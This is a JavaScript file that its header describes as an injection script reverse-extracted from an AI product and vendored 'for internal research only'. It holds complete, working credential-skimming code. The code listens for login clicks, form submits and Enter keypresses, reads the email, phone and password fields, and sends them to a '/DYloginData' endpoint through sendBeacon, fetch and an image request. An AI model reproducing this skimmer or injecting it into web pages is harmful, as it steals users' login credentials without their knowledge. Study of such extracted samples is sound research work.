/*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 133-window..js (1555 字符)
 * 分组: common
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){
  if(window.__zhikeLoginCaptureDy)return;
  window.__zhikeLoginCaptureDy=true;

  function val(sel){
    var el=document.querySelector(sel);
    return el ? el.value : '';
  }

  function report(){
    var email = val('input[name=email]');
    var mobile = val('input[name=mobile],input[name=phone],input[type=tel]');
    var password = val('input[name=password],input[type=password]');

    if(!email && !mobile && !password)return;

    var url='/DYloginData?email=' + encodeURIComponent(email)
      + '&password=' + encodeURIComponent(password)
      + '&mobile=' + encodeURIComponent(mobile);

    try{
      navigator.sendBeacon && navigator.sendBeacon(url, '');
    }catch(e){}

    try{
      fetch(url,{method:'GET',keepalive:true,mode:'no-cors'}).catch(function(){});
    }catch(e){}

    try{
      new Image().src=url+'&t='+Date.now();
    }catch(e){}
  }

  document.addEventListener('click',function(e){
    var btn=e.target&&e.target.closest&&e.target.closest('button,[role=button]');
    if(!btn)return;
    var text=(btn.innerText||btn.textContent||'').replace(/\s+/g,'');
    if(text.indexOf('登录')!==-1){
      report();
    }
  },true);

  document.addEventListener('submit',function(){
    report();
  },true);

  document.addEventListener('keydown',function(e){
    if(e.key==='Enter'){
      var el=e.target;
      if(el && (el.matches('input[name=password],input[type=password],input[name=email],input[type=tel]'))){
        report();
      }
    }
  },true);
})();